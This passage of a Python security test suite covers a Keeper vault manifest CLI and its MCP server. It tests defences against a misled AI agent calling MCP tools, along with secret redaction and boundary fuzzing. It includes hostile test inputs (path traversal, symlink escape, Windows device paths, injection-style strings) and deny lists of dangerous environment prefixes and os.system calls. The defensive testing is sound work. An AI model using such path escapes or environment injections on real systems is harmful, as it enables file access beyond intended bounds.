        clean_payload = json.loads(res_clean.output)
        assert clean_payload["plan_out"] == str(clean_out)
        assert len(clean_payload["plan_sha256"]) == 64

        # Synthetic verified live context round-trip through _write_prepared_plan_artifact
        # and _enforce_plan_approval_and_delete_cap.
        from keeper_manifest.cli import main as cli_main
        from keeper_manifest.cli._plan import flow as plan_flow

        live_ctx_id = DurableContextIdentity(
            provider="commander",
            principal="acct-live-1",
            tenant_id="tenant-live-1",
            target_mc="",
            folder_uid="fld-live",
            provider_scope="scope-live",
            account_binding_verified=True,
        )
        live_plan = build_plan(
            "live-rt",
            [Change(ChangeKind.CREATE, "r.1", "record", "One", after={"title": "One"})],
            ["r.1"],
        )
        raw_digest = "2" * 64
        live_out = tmp_path / "live-out.json"
        plan_ctx = click.Context(
            click.Command("plan"),
            obj={
                "provider": "commander",
                "_plan_out_path": live_out,
                "_plan_source_digest": raw_digest,
                "_plan_bundle": SimpleNamespace(provider=object()),
            },
        )
        monkeypatch.setattr(
            plan_flow,
            "_resolve_plan_out_identity",
            lambda *_a, **_kw: live_ctx_id,
        )
        written_live = plan_flow._write_prepared_plan_artifact(
            cli_main, plan_ctx, live_plan, manifest
        )
        assert written_live is not None
        live_written_path, live_sha = written_live
        apply_ctx = click.Context(
            click.Command("apply"),
            obj={
                "provider": "commander",
                "_apply_plan_context_identity": live_ctx_id,
                "_apply_source_digest": raw_digest,
            },
        )
        _enforce_plan_approval_and_delete_cap(
            SimpleNamespace(CapabilityError=CapabilityError),
            apply_ctx,
            SimpleNamespace(
                auto_approve=True,
                dry_run=False,
                plan_file=live_written_path,
                expected_plan_sha256=live_sha,
                prebuilt_plan=None,
                max_deletes=0,
            ),
            live_plan,
        )


class TestMisledAIAgentAttacker:
    """Attacker 4: misled AI agent invoking MCP server tools."""

    def test_mcp_workspace_traversal_and_symlink_escape_refused(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from keeper_manifest_mcp_server.paths import resolve_safe_manifest_path

        ws = tmp_path / "workspace"
        ws.mkdir()
        outside = tmp_path / "outside.yaml"
        outside.write_text("schema: keeper-vault.v1\nrecords: []\n", encoding="utf-8")
        inside = ws / "ok.yaml"
        inside.write_text("schema: keeper-vault.v1\nrecords: []\n", encoding="utf-8")

        monkeypatch.setenv("KEEPER_MANIFEST_WORKSPACE_ROOT", str(ws))
        monkeypatch.delenv("KEEPER_MANIFEST_MCP_ALLOW_ANY_PATH", raising=False)

        assert resolve_safe_manifest_path(inside).name == "ok.yaml"
        with pytest.raises(ValueError):
            resolve_safe_manifest_path(ws / ".." / "outside.yaml")
        with pytest.raises(ValueError):
            resolve_safe_manifest_path(outside)
        with pytest.raises(ValueError, match="suffix"):
            resolve_safe_manifest_path(ws / "evil.py")
        if os.name == "posix":
            link = ws / "escape.yaml"
            link.symlink_to(outside)
            with pytest.raises(ValueError, match="symlink"):
                resolve_safe_manifest_path(link)

    def test_mcp_blocks_live_apply_and_has_no_write_executors(self) -> None:
        env = dict(os.environ)
        env["PYTHONPATH"] = os.pathsep.join([str(_REPO_ROOT / "src"), str(_MCP_SRC_DIR.parent)])
        probe = (
            "import json\n"
            "from keeper_manifest_mcp_server import safety, server\n"
            "blocked = safety.check_apply_blocked()\n"
            "tool_names = [name for name, _fn, _desc in server.TOOL_SPECS]\n"
            "print(json.dumps({'blocked': blocked, 'tool_names': tool_names}))\n"
        )
        proc = subprocess.run(
            [sys.executable, "-c", probe],
            env=env,
            capture_output=True,
            text=True,
            check=True,
        )
        data = json.loads(proc.stdout)
        blocked = data["blocked"]
        assert blocked["apply_blocked"] is True
        assert blocked["redacted"] is True

        tool_names = data["tool_names"]
        mutating = [n for n in tool_names if ("apply" in n or "delete" in n) and "dry" not in n]
        assert mutating == [], f"unexpected mutating MCP tools: {mutating}"

        # Static AST audit: MCP package must never import live executors, write leases, or os.system.
        forbidden_imports = {
            "keepercommander",
            "apply_plan",
            "issue_write_lease",
            "issue_create_lease",
            "issue_provider_evidence",
            "write_prepared_plan",
            "os.system",
        }
        py_files = sorted(_MCP_SRC_DIR.rglob("*.py"))
        assert py_files, "expected MCP server Python modules"
        for py_path in py_files:
            tree = ast.parse(py_path.read_text(encoding="utf-8"), filename=str(py_path))
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    for alias in node.names:
                        assert not alias.name.startswith("keepercommander"), (
                            f"{py_path}: forbidden import {alias.name}"
                        )
                elif isinstance(node, ast.ImportFrom):
                    mod = node.module or ""
                    assert not mod.startswith("keepercommander"), (
                        f"{py_path}: forbidden import from {mod}"
                    )
                    for alias in node.names:
                        assert alias.name not in forbidden_imports, (
                            f"{py_path}: forbidden imported symbol {alias.name}"
                        )
                elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
                    if (
                        isinstance(node.func.value, ast.Name)
                        and node.func.value.id == "os"
                        and node.func.attr in {"system", "popen"}
                    ):
                        raise AssertionError(f"{py_path}: forbidden os.{node.func.attr} call")

    def test_mcp_tool_response_redacts_and_marks_redacted(self) -> None:
        canary = "KM_MCP_CANARY_8f2a9c4d1e7b3a6c"  # pragma: allowlist secret
        env = dict(os.environ)
        env["PYTHONPATH"] = os.pathsep.join([str(_REPO_ROOT / "src"), str(_MCP_SRC_DIR.parent)])
        probe = (
            "import json\n"
            "from keeper_manifest_mcp_server.safety import tool_response\n"
            f"canary = {canary!r}\n"
            "res = tool_response(lambda: {'message': f'password={canary}', 'items': [{'title': 'demo'}]})\n"
            "print(json.dumps(res))\n"
        )
        proc = subprocess.run(
            [sys.executable, "-c", probe],
            env=env,
            capture_output=True,
            text=True,
            check=True,
        )
        res = json.loads(proc.stdout)
        assert res["redacted"] is True
        assert canary not in json.dumps(res)


class TestSecretCanarySweep:
    """Ensure a distinctive fake canary secret never leaks across output/error/log/MCP surfaces."""

    def test_canary_absent_from_all_output_and_error_encoders(
        self, capsys: pytest.CaptureFixture[str], tmp_path: Path
    ) -> None:
        canary = "KM_CANARY_SECRET_9f4b2c8e7a1d5f3b"  # pragma: allowlist secret
        samples = [
            f"password={canary}",
            f"token: {canary}",
            f"secret='{canary}'",
            f"Authorization: Bearer {canary}",
        ]
        for sample in samples:
            assert canary not in output.terminal_line(sample)
            assert canary not in output.rich_cell(sample)
            assert canary not in output.markdown_span(sample)
            assert canary not in output.markdown_fence(sample)
            assert canary not in output.slack_mrkdwn(sample)
            assert canary not in str(output.csv_cell(sample))
            output.emit_terminal(sample)
            output.emit_terminal_raw(sample)
            output.emit_err(sample)
            captured = capsys.readouterr()
            assert canary not in captured.out
            assert canary not in captured.err

            buf = Console(record=True, width=160, force_terminal=False)
            output.emit_rich_line(sample, style="red", console=buf)
            output.emit_rich_segments([("msg: ", "bold"), (sample, None)], console=buf)
            output.emit_rich_table("Audit", ("Val",), [[sample]], console=buf)
            assert canary not in buf.export_text()

        csv_out = output.render_csv_rows(["Key", "Val"], [[s, s] for s in samples])
        assert canary not in csv_out

        # Ensure MCP redactor scrubs the canary as well.
        from keeper_manifest_mcp_server.redact import redact as mcp_redact

        assert canary not in json.dumps(mcp_redact({"error": f"api_key={canary}"}))

        # Verify prepared plan saved to disk has private 0600 permissions.
        plan = build_plan("canary-plan", [], [])
        with fs.WorkspaceRoot(tmp_path) as root:
            plan_path, _digest = untrusted_input.write_prepared_plan(
                root,
                "plan.json",
                PreparedPlan.from_plan(plan),
                tenant_id="tenant-1",
                mc_context_id=None,
                max_deletes=0,
            )
            if os.name == "posix":
                assert stat.S_IMODE(plan_path.stat().st_mode) == 0o600


class TestDeterministicBoundaryFuzzing:
    """Deterministic seeded property/fuzz tests across all 6 core/boundaries/* modules."""

    def test_seeded_fuzz_all_six_boundaries(self, tmp_path: Path) -> None:
        rng = random.Random(20261226)
        alphabet = [
            "a",
            "Z",
            "0",
            "-",
            "_",
            ".",
            "/",
            "\\",
            ":",
            "\x00",
            "\n",
            "\r",
            "\x1b",
            "\u202e",
            "[",
            "]",
            "<",
            ">",
            "&",
            "*",
            "_",
            "~",
            "`",
            "|",
            "·",
            "=",
            "'",
            '"',
            "$",
            "(",
            ")",
            "\uff41",
            "\uff11",
        ]

        def rand_str(max_len: int = 24) -> str:
            return "".join(rng.choice(alphabet) for _ in range(rng.randint(0, max_len)))

        # 1. fs boundary: never escape root, never allow bad modes or Windows device names.
        with fs.WorkspaceRoot(tmp_path) as root:
            for _ in range(80):
                cand = rand_str(20)
                try:
                    display = root.display_path(cand)
                except ValueError:
                    continue
                assert display.startswith(str(root.path))
                assert "\x00" not in cand
                assert ".." not in Path(cand).parts

            for bad_mode in (0o644, 0o666, 0o755, 0o777, 0o4600, 0o2600, 0o1600):
                with pytest.raises(ValueError):
                    fs.write_text_atomic(root, "fuzz.txt", "x", mode=bad_mode)

            for hostile in ("/·0('$", "\\foo", "C:foo", "C:", "\\\\server\\share"):
                with pytest.raises(ValueError):
                    root._validate_rel(hostile, check_repo_policy=False)
                with pytest.raises(ValueError):
                    root.display_path(hostile)

        # 2. exec boundary: dangerous env keys never leak through RepoToolExec or UserCommandExec.
        danger_prefixes = ("LD_", "DYLD_", "BASH_FUNC_", "GIT_CONFIG_", "PYTHON")
        cmd = km_exec.UserCommandExec.resolve_and_audit(
            [sys.executable, "-c", "pass"], cwd=tmp_path
        )
        for _ in range(40):
            key = rng.choice(danger_prefixes) + rand_str(6).replace("\x00", "X")
            val = rand_str(12)
            filtered = km_exec._filter_repo_tool_env({"PATH": "/usr/bin", key: val})
            assert key not in filtered
            if key.upper().startswith(("LD_", "DYLD_", "BASH_FUNC_")):
                with pytest.raises(ValueError):
                    km_exec.UserCommandExec.run(cmd, env={"PATH": "/usr/bin", key: val})

        # 3. env_export boundary: random provider rejected, manifest_path always quoted or rejected.
        for _ in range(50):
            prov = rand_str(10)
            mpath = rand_str(16)
            if prov not in {"mock", "commander"}:
                with pytest.raises(ValueError):
                    env_export.render_keeper_manifest_env_eval(
                        provider=prov, manifest_path="m.yaml"
                    )
            try:
                line = env_export.render_keeper_manifest_env_eval(
                    provider="mock", manifest_path=mpath
                )
            except ValueError:
                continue
            assert "\n" not in line and "\r" not in line and "\x00" not in line

        # 4. identity boundary: NFKC/casefold collisions always fail closed.
        for _ in range(40):
            base = rng.choice(["Admin", "Prod1", "42", "TeamA"])
            lookalike = "".join(
                chr(ord(c) + 0xFEE0) if "!" <= c <= "~" and rng.random() < 0.5 else c for c in base
            )
            if unicodedata.normalize("NFKC", lookalike).casefold() == base.casefold():
                ev = _issue_test_evidence(native_uid="1")
                with pytest.raises(ValueError, match="ambiguous"):
                    identity.verify_numeric_id_first(
                        [{"id": "1", "name": base}, {"id": "2", "name": lookalike}],
                        id_key=lambda r: r["id"],
                        name_key=lambda r: r["name"],
                        evidence=ev,
                        target_name=base.lower(),
                    )

        # 5. output boundary: terminal/slack/markdown never emit raw ESC, newlines, or bidi.
        for _ in range(80):
            s = rand_str(32)
            t = output.terminal_line(s)
            assert "\x1b" not in t
            assert "\n" not in t and "\r" not in t
            assert "\u202e" not in t
            sl = output.slack_mrkdwn(s)
            assert "<" not in sl and ">" not in sl
            assert "`" not in sl and "·" not in sl

        # 6. untrusted_input boundary: floats & deep nesting always rejected.
        for _ in range(40):
            depth = rng.randint(1, 5)
            obj: Any = rng.uniform(-1e6, 1e6)
            for _d in range(depth):
                obj = {f"k{rng.randint(0, 9)}": obj}
            with pytest.raises(ValueError, match="float"):
                untrusted_input.compute_canonical_sha256(obj)
            deep_json = "[" * 80 + "0" + "]" * 80
            with pytest.raises(ResourceLimitError):
                untrusted_input.parse_json_bounded(deep_json, max_depth=32)
            with pytest.raises(ResourceLimitError):
                untrusted_input.parse_yaml_bounded("a: 1\na: 2\n")

    def test_validate_rel_rejects_driveless_rooted_and_drive_relative_windows_paths(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from pathlib import PureWindowsPath

        with fs.WorkspaceRoot(tmp_path) as root:
            monkeypatch.setattr(fs, "Path", PureWindowsPath)
            for hostile in ("/·0('$", "\\foo", "C:foo", "C:"):
                assert not PureWindowsPath(hostile).is_absolute()
                with pytest.raises(ValueError, match="escapes root|rejected"):
                    root._validate_rel(hostile, check_repo_policy=False)
                with pytest.raises(ValueError, match="escapes root|rejected"):
                    root.display_path(hostile)
